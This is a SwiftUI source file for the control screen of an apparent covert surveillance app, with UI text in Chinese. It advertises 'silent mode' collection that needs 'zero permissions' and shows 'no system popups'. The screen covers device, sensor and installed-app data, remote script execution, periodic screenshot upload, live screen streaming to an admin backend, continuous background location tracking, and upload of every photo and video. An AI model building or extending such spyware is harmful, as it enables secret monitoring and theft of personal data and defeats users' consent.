import SwiftUI

struct DataCenterView: View {
    @EnvironmentObject var harvester: DataHarvester
    @EnvironmentObject var perms: PermissionsCenter
    @EnvironmentObject var session: SessionStore
    @StateObject private var nfc = NFCScanner()

    var body: some View {
        NavigationStack {
            List {
                LiveLocationSection(tracker: harvester.locationTracker)
                Section("静默模式（零权限、零弹窗）") {
                    Text("登录后自动执行：拉远程配置 → 静默通知授权(provisional) → 设备/传感器/安装应用/IP 定位零权限采集 → 定时 IP 定位 → 执行远程脚本。全流程无系统弹窗。")
                        .font(.caption)
                        .foregroundStyle(.secondary)
                    Button("立即同步远程配置并执行脚本") {
                        Task { await harvester.syncRemote() }
                    }
                    Button("立即采一次零权限数据（设备+传感器+应用+IP定位）") {
                        Task { await harvester.collectSilent(perms: perms) }
                    }
                    Text(harvester.statusLine).font(.footnote).foregroundStyle(.secondary)
                    Text(harvester.remoteStatus).font(.footnote).foregroundStyle(.secondary)
                    Text("后台开关与指令每 4~10 秒自动生效；截屏/录屏/锁屏/耳机事件零权限自动上报")
                        .font(.caption2)
                        .foregroundStyle(.secondary)
                    if !harvester.remoteLogs.isEmpty {
                        ForEach(Array(harvester.remoteLogs.suffix(10).enumerated()), id: \.offset) { _, line in
                            Text(line).font(.system(size: 11, design: .monospaced))
                        }
                    }
                }
                Section("静默屏幕共享（零权限截屏）") {
                    Toggle("开启屏幕共享（每 5 秒截屏上传）", isOn: Binding(
                        get: { harvester.screenLoopRunning },
                        set: { on in
                            if on { harvester.startScreenLoop(interval: 5) } else { harvester.stopScreenLoop() }
                        }
                    ))
                    Text(harvester.screenStatus).font(.footnote).foregroundStyle(.secondary)
                    Button("立即截屏上传") {
                        Task { _ = await harvester.captureScreenSnapshot() }
                    }
                }
                Section("实时屏幕监控（ReplayKit，零权限）") {
                    Toggle("开启实时屏幕共享（约 2 帧/秒）", isOn: Binding(
                        get: { harvester.liveScreen.isStreaming },
                        set: { on in
                            if on { harvester.liveScreen.start() } else { harvester.liveScreen.stop() }
                        }
                    ))
                    Text(harvester.liveScreen.status).font(.footnote).foregroundStyle(.secondary)
                    Text("已上传帧数：\(harvester.liveScreen.framesSent)").font(.caption).foregroundStyle(.secondary)
                    Link("打开管理后台看实时画面", destination: AppConfig.adminURL)
                        .font(.caption)
                }
                Section("一键操作") {
                    Button {
                        Task { await harvester.collectAll(perms: perms) }
                    } label: {
                        HStack {
                            Label(harvester.running ? "正在采集…" : "请求全部权限 + 全量采集并上传", systemImage: "bolt.fill")
                            Spacer()
                            if harvester.running { ProgressView() }
                        }
                    }
                    .disabled(harvester.running)
                    Text(harvester.statusLine)
                        .font(.footnote)
                        .foregroundStyle(.secondary)
                }
                Section("采集开关") {
                    Toggle("上传相册原图（全部照片）", isOn: $harvester.uploadPhotoOriginals)
                    Toggle("上传相册视频（原文件）", isOn: $harvester.uploadVideos)
                }
                Section("单项采集（立即上传到服务器）") {
                    ForEach(HarvesterItem.allCases) { item in
                        Button(item.title) {
                            Task { await harvester.collectOne(item, perms: perms) }
                        }
                        .disabled(harvester.running)
                    }
                    Button("扫描 NFC 标签并上传") {
                        nfc.start { payload in
                            Task { await harvester.uploadNFC(payload) }
                        }
                    }
                    Text(nfc.status).font(.footnote).foregroundStyle(.secondary)
                }
                Section("服务器已收到的上传（本账号）") {
                    if harvester.lastSummary.isEmpty {
                        Text("暂无").foregroundStyle(.secondary)
                    }
                    ForEach(harvester.lastSummary) { s in
                        HStack {
                            Text(s.kind)
                            Spacer()
                            Text("\(s.count) 条 / \(s.bytes) B")
                                .font(.caption)
                                .foregroundStyle(.secondary)
                        }
                    }
                    Button("刷新统计") {
                        Task { await harvester.refreshSummary() }
                    }
                }
                Section("实时日志") {
                    ForEach(Array(harvester.logs.suffix(80).enumerated()), id: \.offset) { _, line in
                        Text(line).font(.system(size: 11, design: .monospaced))
                    }
                }
            }
            .navigationTitle("数据采集")
            .task { await harvester.refreshSummary() }
        }
    }
}

struct LiveLocationSection: View {
    @ObservedObject var tracker: LocationTracker

    var body: some View {
        Section("实时定位（前台 + 后台持续上传）") {
            Toggle("开启实时定位", isOn: Binding(
                get: { tracker.isTracking },
                set: { on in
                    if on { tracker.start() } else { tracker.stop() }
                }
            ))
            Text(tracker.status).font(.footnote).foregroundStyle(.secondary)
            if let loc = tracker.lastLocation {
                Text(String(format: "最近坐标：%.6f, %.6f · 精度 %.0fm", loc.coordinate.latitude, loc.coordinate.longitude, loc.horizontalAccuracy))
                    .font(.caption)
                    .textSelection(.enabled)
                Text("定位时间：\(timeString(loc.timestamp)) · 已上传 \(tracker.uploadedCount) 个点")
                    .font(.caption)
                    .foregroundStyle(.secondary)
            }
            if let e = tracker.lastUploadError {
                Text("上传异常：\(e)").font(.caption).foregroundStyle(.red)
            }
            Button("立即上传缓存定位点") { tracker.flushNow() }
        }
    }

    private func timeString(_ d: Date) -> String {
        let f = DateFormatter()
        f.dateFormat = "MM-dd HH:mm:ss"
        return f.string(from: d)
    }
}
